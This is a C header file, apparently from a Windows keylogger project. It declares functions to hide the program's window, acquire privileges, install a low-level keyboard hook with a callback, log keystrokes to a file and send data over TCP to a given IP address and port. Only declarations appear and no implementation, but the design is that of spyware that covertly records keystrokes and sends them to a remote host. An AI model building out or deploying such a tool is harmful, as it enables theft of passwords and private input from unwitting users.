#ifndef __WINKEY_H__
#define __WINKEY_H__

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0A00
#define NTDDI_VERSION 0x0A000000

#ifndef WINVER
#define WINVER 0x0A00           // Windows 10
#endif

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00     // Windows 10
#endif

#ifndef NTDDI_VERSION
#define NTDDI_VERSION NTDDI_WIN10
#endif

#define Vk_SHIFT 160
#define Vk_ALT   164

#pragma warning(push)
#pragma warning(pop)
#pragma warning(disable: 4820)  // Padding warnings
#pragma warning(disable: 4242)  // Conversion warnings
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "userenv.lib")

#include <stdio.h>
#include <windows.h>
#include <errno.h>
#include <winuser.h>
#include <libloaderapi.h>
#include <stdbool.h>
#include <string.h>
#include <stdlib.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <process.h>
#include <wtsapi32.h>
#include <userenv.h>

extern HHOOK g_Hook;
extern FILE *LogFile;

/* Window */
void    HideWindow(void);

/* Key Hook */
bool    SetupKeyHook(void);
void    RemoveKeyHook(void);
bool    Keylogger(void);
bool    AcquirePrivileges(void);

/*Callback*/
LRESULT CALLBACK    KeyboardProc(int code, WPARAM wParam, LPARAM lParam);


/* TCP */
bool    InitTCP(const char *ip, int port);
void    SendTCP(const char* data);
void    CleanupTCP(void);

#endif